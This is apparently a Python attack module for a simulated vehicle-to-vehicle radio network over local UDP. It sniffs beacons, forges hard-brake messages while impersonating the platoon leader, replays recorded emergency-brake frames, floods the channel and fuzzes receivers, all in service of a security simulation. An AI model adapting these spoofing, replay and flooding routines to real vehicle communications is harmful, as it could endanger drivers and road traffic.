"""Radio attacks: a sniffer and transmitter that only uses the air (UDP).

The attacker never touches the simulator's memory. It learns everything the way a
real attacker with a cheap radio would: by listening to broadcasts.
"""
from __future__ import annotations

import os
import random
import socket
import threading
import time

from .crypto import CERT_BODY, KeyPair
from .message import BEACON_LEN, FLAG_EEBL, RING_M, T_BEACON, T_CERT, Beacon, ahead_distance

AIR = ("127.0.0.1", 47000)
MAX_LATEST = 128


class Sniffer:
    """Listens to the air and keeps the latest beacon from every sender."""

    def __init__(self, port: int):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.bind(("127.0.0.1", port))
        self.port = self.sock.getsockname()[1]
        self.sock.settimeout(0.3)
        self.lock = threading.Lock()
        self.latest: dict[bytes, tuple[float, Beacon]] = {}
        self.captured: bytes | None = None        # last hard-brake frame heard
        self.captured_at = 0.0
        self.on_frame = None
        self._running = True

    def start(self) -> "Sniffer":
        threading.Thread(target=self._loop, daemon=True, name="sniffer").start()
        return self

    def stop(self) -> None:
        self._running = False
        try:
            self.sock.close()
        except OSError:
            pass

    def clear(self) -> None:
        """Forget everything heard (after a reset the vehicles have new keys)."""
        with self.lock:
            self.latest.clear()
            self.captured, self.captured_at = None, 0.0

    def _loop(self) -> None:
        while self._running:
            try:
                data, _ = self.sock.recvfrom(2048)
            except (socket.timeout, OSError):
                continue
            if len(data) == BEACON_LEN and data[0] == T_BEACON:
                try:
                    b = Beacon.decode(data)
                except ValueError:
                    continue
                now = time.time()
                with self.lock:
                    if b.digest in self.latest:
                        del self.latest[b.digest]
                    elif len(self.latest) >= MAX_LATEST:
                        self.latest = {d: v for d, v in self.latest.items() if now - v[0] <= 1.5}
                        while len(self.latest) >= MAX_LATEST:
                            self.latest.pop(next(iter(self.latest)))
                    self.latest[b.digest] = (now, b)
                    if b.eebl and b.accel < -3.0:     # record a real-looking hard brake
                        self.captured, self.captured_at = data, now
                if self.on_frame:
                    self.on_frame(data, b)

    def vehicles(self, max_age: float = 1.5) -> list[Beacon]:
        now = time.time()
        with self.lock:
            return [b for t, b in self.latest.values() if now - t <= max_age]

    def platoon_leader(self) -> Beacon | None:
        """The vehicle with the biggest empty road ahead of it leads the platoon."""
        vs = self.vehicles()
        if not vs:
            return None
        if len(vs) == 1:
            return vs[0]
        ordered = sorted(vs, key=lambda v: v.s)
        n = len(ordered)
        best, best_gap = None, -1.0
        for i, v in enumerate(ordered):
            gap = ahead_distance(v.s, ordered[(i + 1) % n].s)
            if gap > best_gap:
                best, best_gap = v, gap
        return best


def _send(sock: socket.socket, data: bytes) -> None:
    sock.sendto(data, AIR)


def forge_brake(sniffer: Sniffer, log=print, stop: threading.Event | None = None) -> int:
    """Impersonate the platoon leader and broadcast a fake hard brake 25 m ahead of it.
    Uses the leader's real certificate digest, the next sequence numbers and the
    current time, so only the signature can give it away."""
    lead = sniffer.platoon_leader()
    if lead is None:
        log("No vehicles heard yet.")
        return 0
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        me = KeyPair()
        # a home-made certificate signed by the attacker instead of the authority
        body = CERT_BODY.pack(1, me.public_bytes, int(time.time()) - 60, int(time.time()) + 86400, os.urandom(8))
        _send(sock, bytes([T_CERT]) + body + me.sign(body))
        sent = 0
        for i in range(6):
            if stop and stop.is_set():
                break
            b = Beacon.build(lead.digest, lead.seq + 1 + i, time.time(), (lead.s + 25.0 + i * 1.0) % RING_M,
                             max(lead.speed - i * 0.7, 0.0), -7.0, FLAG_EEBL)
            b.sig = me.sign(b.body())
            _send(sock, b.encode())
            sent += 1
            if stop.wait(0.1) if stop else time.sleep(0.1):
                break
    log(f"Sent {sent} forged hard-brake frames impersonating sender {lead.digest.hex()} at s={lead.s + 25:.0f} m.")
    return sent


def replay(sniffer: Sniffer, frame: bytes | None = None, target_digest: bytes | None = None,
           before_send=None, timeout: float = 70.0, log=print, stop: threading.Event | None = None) -> bool:
    """Re-transmit a recorded genuine hard-brake frame when traffic reaches that spot."""
    frame = frame or sniffer.captured
    if not frame:
        log("Nothing recorded yet. Trigger a real emergency brake first so the attacker can record it.")
        return False
    old = Beacon.decode(frame)
    log(f"Recorded frame: hard brake at s={old.s:.0f} m, {time.time() - old.ts:.0f} s ago. Waiting for traffic to approach...")
    t_end = time.time() + timeout
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        min_age = 8.0   # replay well after the original, so it is a genuine replay, not a duplicate
        if time.time() - old.ts < min_age:
            log(f"Waiting until the recording is {min_age:.0f} s old...")
        while time.time() < t_end:
            if stop and stop.is_set():
                return False
            if time.time() - old.ts < min_age:
                if stop.wait(0.05) if stop else time.sleep(0.05):
                    return False
                continue
            vs = sniffer.vehicles()
            if target_digest:
                vs = [v for v in vs if v.digest == target_digest]
            behind = [ahead_distance(v.s, old.s) for v in vs if v.digest != old.digest]
            if any(40.0 <= d <= 200.0 for d in behind):
                if before_send:
                    before_send(old)
                for _ in range(4):
                    if stop and stop.is_set():
                        return False
                    _send(sock, frame)
                    if stop.wait(0.1) if stop else time.sleep(0.1):
                        return False
                log(f"Replayed the recorded frame 4 times ({time.time() - old.ts:.0f} s after it was first sent).")
                return True
            if stop.wait(0.05) if stop else time.sleep(0.05):
                return False
    log("Timed out waiting for traffic.")
    return False


def junk_frame(rnd: random.Random, base: float, now: float | None = None) -> bytes:
    """One flood frame: 60% fake certificates (expensive to check), 40% hard-brake
    beacons from made-up senders near position `base`. Signatures are random bytes."""
    now = time.time() if now is None else now
    if rnd.random() < 0.6:
        body = CERT_BODY.pack(1, b"\x02" + os.urandom(32), int(now) - 60, int(now) + 86400, os.urandom(8))
        return bytes([T_CERT]) + body + os.urandom(64)
    b = Beacon.build(os.urandom(8), rnd.randrange(65536), now, (base + rnd.uniform(-200, 60)) % RING_M,
                     20.0, -7.0, FLAG_EEBL)
    return b.body() + os.urandom(64)


def flood(sniffer: Sniffer, rate: int = 2500, seconds: float = 6.0, log=print,
          stop: threading.Event | None = None) -> int:
    """Flood the channel with junk: fake certificates (expensive to check) and
    hard-brake beacons from made-up senders near the platoon."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        lead = sniffer.platoon_leader()
        base = lead.s if lead else 0.0
        rnd = random.Random()
        sent, t_end = 0, time.time() + max(0.0, seconds)
        burst = max(1, rate // 100)
        while time.time() < t_end:
            if stop and stop.is_set():
                break
            for _ in range(burst):
                _send(sock, junk_frame(rnd, base))
                sent += 1
            if stop.wait(0.01) if stop else time.sleep(0.01):
                break
    rate_s = sent / seconds if seconds > 0 else 0.0
    log(f"Flooded {sent} junk frames in {seconds:.0f} s (~{rate_s:.0f}/s).")
    return sent


def fuzz_frames(rnd: random.Random, seeds: list[bytes], count: int):
    """Malformed and mutated frames, built from real ones heard on the air.
    Each is labelled with how it was made, so a crash can be reproduced."""
    seeds = [s for s in seeds if s] or [bytes([T_BEACON]) + bytes(BEACON_LEN - 1)]
    for _ in range(count):
        base = bytearray(rnd.choice(seeds))
        kind = rnd.randrange(8)
        if kind == 0:
            yield "random", os.urandom(rnd.randrange(0, 300))
        elif kind == 1:
            yield "truncated", bytes(base[:rnd.randrange(0, len(base))])
        elif kind == 2:
            yield "extended", bytes(base) + os.urandom(rnd.randrange(1, 40))
        elif kind == 3:
            for _ in range(rnd.randrange(1, 9)):
                i = rnd.randrange(len(base))
                base[i] ^= 1 << rnd.randrange(8)
            yield "bit-flip", bytes(base)
        elif kind == 4:
            base[0] = rnd.randrange(256)
            yield "wrong-type", bytes(base)
        elif kind == 5:                      # overwrite a field with all-zeros or all-ones
            i = rnd.randrange(1, max(2, len(base) - 1))
            n = rnd.randrange(1, 9)
            base[i:i + n] = (b"\xff" if rnd.random() < 0.5 else b"\x00") * n
            yield "extreme-field", bytes(base[:len(base)])
        elif kind == 6:
            yield "empty-or-tiny", os.urandom(rnd.randrange(0, 3))
        else:
            yield "type-confusion", bytes([T_CERT if base[0] == T_BEACON else T_BEACON]) + bytes(base[1:])


def fuzz(sniffer: Sniffer, count: int = 20000, rate: int = 4000, log=print) -> int:
    """Send malformed frames into the air. A robust receiver drops every one and keeps running."""
    seeds = [b.encode() for b in sniffer.vehicles()]
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        rnd = random.Random()
        sent, burst = 0, max(1, rate // 100)
        for _, frame in fuzz_frames(rnd, seeds, count):
            _send(sock, frame)
            sent += 1
            if sent % burst == 0:
                time.sleep(0.01)
    log(f"Sent {sent} malformed frames (random, truncated, bit-flipped, extreme fields, type confusion).")
    return sent
